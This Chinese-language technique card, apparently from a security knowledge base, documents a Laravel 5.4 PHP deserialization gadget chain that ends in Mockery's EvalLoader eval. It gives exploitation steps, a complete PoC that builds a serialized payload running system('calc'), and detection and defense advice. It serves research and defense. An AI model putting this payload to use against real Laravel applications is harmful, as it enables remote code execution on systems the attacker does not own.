---
id: web-php-deserialization-laravel54-pendingbroadcast-bus-dispatcher-evalloader-eval
title: Laravel 5.4 POP 链：PendingBroadcast::__destruct → Bus\Dispatcher::dispatchToQueue 的 queueResolver 设为 [EvalLoader, load] → Mockery EvalLoader eval 任意 PHP 代码
type: scenario
domain: web
path: web/php/deserialization
technique: laravel54-pendingbroadcast-bus-dispatcher-evalloader-eval
aliases:
- Laravel 5.4 EvalLoader 链
- queueResolver EvalLoader
- Bus Dispatcher eval
- Mockery EvalLoader load
- MockDefinition getCode eval
- PendingBroadcast 第六条链
tags:
- php
- laravel
- deserialization
- pop-chain
- bus
- dispatcher
- mockery
- evalloader
- eval
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T01:42:51+08:00'
  notes: 已对照原文与28张图核对：PendingBroadcast→Bus\Dispatcher::dispatch→commandShouldBeQueued(BroadcastEvent implements ShouldQueue)→dispatchToQueue→call_user_func(queueResolver,connection)→EvalLoader::load→class_exists(getClassName(),false)→eval('?>'.getCode()) 与图17/18/19/20/21/24/25/26/28 一致；图27 计算器+RuntimeException(Queue resolver did not return a Queue implementation) 佐证 eval 已执行；exp-1/exp-2 两种 config 写法与原文一致。--force 理由成立：dedup top laravel51-objectstatetoken-validator-evalloader 卡入口 WindowsPipes/ObjectStateToken 与中间 Validator 不同，仅 sink 相同，非同链。未验证点：未本机复跑；frontmatter 无 sources/source_url。
---

## 一句话结论

Laravel 5.4 中 `PendingBroadcast::__destruct()` 调 `$this->events->dispatch($this->event)`；把 `events` 设为 `Illuminate\Bus\Dispatcher`、`event` 设为实现 `ShouldQueue` 且带 `connection` 属性的 `BroadcastEvent`，`dispatchToQueue()` 会执行 `call_user_func($this->queueResolver, $connection)`。把 `queueResolver` 设为 `[Mockery\Loader\EvalLoader 实例, 'load']`、`connection` 设为 `Mockery\Generator\MockDefinition`（类名不存在、代码可控），即可走到 `EvalLoader::load()` 的 `eval("?>" . $definition->getCode())` 执行任意 PHP 代码。

## 原理

- **入口与转发**：`PendingBroadcast::__destruct()` → `Bus\Dispatcher::dispatch($command)`。当 `$this->queueResolver` 非空且 `commandShouldBeQueued($command)`（即 `$command instanceof ShouldQueue`）为真时进入 `dispatchToQueue($command)`。
- **命令载体**：`Illuminate\Broadcasting\BroadcastEvent` 声明 `implements ShouldQueue` 且 `use Queueable`，trait 提供 `public $connection`；把 `connection` 设为任意对象即可进入 `dispatchToQueue` 的 `$connection = isset($command->connection) ? $command->connection : null;`。
- **sink 1（回调可控）**：`$queue = call_user_func($this->queueResolver, $connection);`。`queueResolver` 是受保护属性，反序列化可控；设为 `[EvalLoader, 'load']`（数组回调）后，`$connection`（MockDefinition 对象）作为唯一参数传入。
- **sink 2（eval）**：`Mockery\Loader\EvalLoader::load(MockDefinition $definition)` 先判断 `if (class_exists($definition->getClassName(), false)) return;`；`MockDefinition::getClassName()` 返回 `$this->config->getName()`，把 `config` 设为 `MockConfiguration`、`name` 设为不存在的类名（如 `H3rmesk1t`）即可让 `class_exists` 为 false；随后 `eval("?>" . $definition->getCode())`，`getCode()` 直接返回可控的 `$this->code`，其中 `<?php ... ?>` 被执行。
- **为什么成立**：`call_user_func` 的回调完全来自反序列化属性，`EvalLoader` 又把「类定义对象里的字符串」直接 `eval`；两处设计都假设输入可信。命令执行发生在 `call_user_func` 内部，之后 `dispatchToQueue` 检查返回值是否实现 `Queue` 接口会抛 `RuntimeException`，但 eval 已执行（原文截图同时出现计算器与异常）。
- **与同文第五条链的区别**：中间链完全相同（PendingBroadcast → Bus\Dispatcher → dispatchToQueue），第五条把 `queueResolver` 设为 `system` 直接执行命令；本条设为 `[EvalLoader,'load']`，最终 sink 变成 `eval`，可执行任意 PHP 代码而非单条系统命令，且依赖 Mockery 类可用。

## 触发条件

- 目标为 Laravel 5.4（原文复现环境）且存在攻击者可控的 `unserialize()` 入口；
- `Illuminate\Broadcasting\PendingBroadcast`、`Illuminate\Bus\Dispatcher`、`Illuminate\Broadcasting\BroadcastEvent` 可加载；
- `Mockery\Loader\EvalLoader`、`Mockery\Generator\MockDefinition`、`Mockery\Generator\MockConfiguration` 可加载（Mockery 常作为开发依赖安装；生产环境未裁剪时可用）；
- eval 为语言结构，通常无法通过 `disable_functions` 禁用；入口未用 `allowed_classes` 白名单。

## 利用步骤

1. 构造 `PendingBroadcast`：`events = new Illuminate\Bus\Dispatcher()`，其 `queueResolver = [new Mockery\Loader\EvalLoader(), 'load']`。
2. `event = new Illuminate\Broadcasting\BroadcastEvent()`，其 `connection = new Mockery\Generator\MockDefinition()`。
3. `MockDefinition.config = new Mockery\Generator\MockConfiguration()`，`config.name = 'H3rmesk1t'`（任意不存在的类名）；`MockDefinition.code = "<?php system('calc');?>"`（任意 PHP 代码）。
4. `serialize()` 后按入口编码提交；析构时进入 `dispatchToQueue → call_user_func([EvalLoader,'load'], MockDefinition) → eval`。
5. 代码执行后可能抛 `RuntimeException: Queue resolver did not return a Queue implementation`，不影响结果。

## PoC

```php
<?php
namespace Mockery\Generator {
    class MockConfiguration { protected $name = 'H3rmesk1t'; }
    class MockDefinition {
        protected $config;
        protected $code;
        public function __construct() {
            $this->config = new MockConfiguration();
            $this->code = "<?php system('calc');?>";
        }
    }
}
namespace Mockery\Loader {
    class EvalLoader {}
}
namespace Illuminate\Bus {
    class Dispatcher {
        protected $queueResolver;
        public function __construct() { $this->queueResolver = [new \Mockery\Loader\EvalLoader(), 'load']; }
    }
}
namespace Illuminate\Broadcasting {
    class BroadcastEvent {
        public $connection;
        public function __construct() { $this->connection = new \Mockery\Generator\MockDefinition(); }
    }
    class PendingBroadcast {
        protected $events;
        protected $event;
        public function __construct() {
            $this->events = new \Illuminate\Bus\Dispatcher();
            $this->event = new BroadcastEvent();
        }
    }
}
namespace {
    echo base64_encode(serialize(new \Illuminate\Broadcasting\PendingBroadcast()));
}
```

原文另给一个变体：`MockDefinition.config` 用 `Symfony\Component\HttpFoundation\Cookie`（`getName()` 返回可控 `$name`），同样让 `class_exists` 为假。

## 变体与关联

- **第五条链（同中间链、不同回调）**：`queueResolver='system'`、`BroadcastEvent.connection='calc'` 直接命令执行，见 [[web-php-deserialization-laravel918-pendingbroadcast-queue-dispatcher-call-user-func-rce]]（Laravel 9.1.8 / CVE-2022-30778，代码路径相同）。
- **EvalLoader sink 的其它入口**：Laravel 5.1 `ObjectStateToken→Validator→EvalLoader` 链见 [[web-php-deserialization-laravel51-objectstatetoken-validator-evalloader-eval]]；本条是 Bus Dispatcher 入口，触发条件与参数载体不同。
- **类名可控的 MockConfiguration**：`MockDefinition::getClassName()` 依赖 `config->getName()`，除 `MockConfiguration` 外任何有 `getName()` 且返回可控字符串的类都可替代（原文 exp-2 用 Symfony Cookie）。

## 检测与防御

- 禁止对不可信输入 `unserialize`；使用 `allowed_classes` 白名单时排除 `PendingBroadcast`、`Bus\Dispatcher`、`BroadcastEvent`、Mockery 的 `EvalLoader`/`MockDefinition`。
- 生产环境移除 Mockery 等开发依赖，减少 gadget 面；审计 `call_user_func($property, ...)` 与 `eval` 组合。
- 日志检测序列化串中的 `Illuminate\\Bus\\Dispatcher`、`Mockery\\Loader\\EvalLoader`、`MockDefinition`；监控 PHP 进程异常代码执行与 eval 行为（如启用禁用 eval 的扩展）。
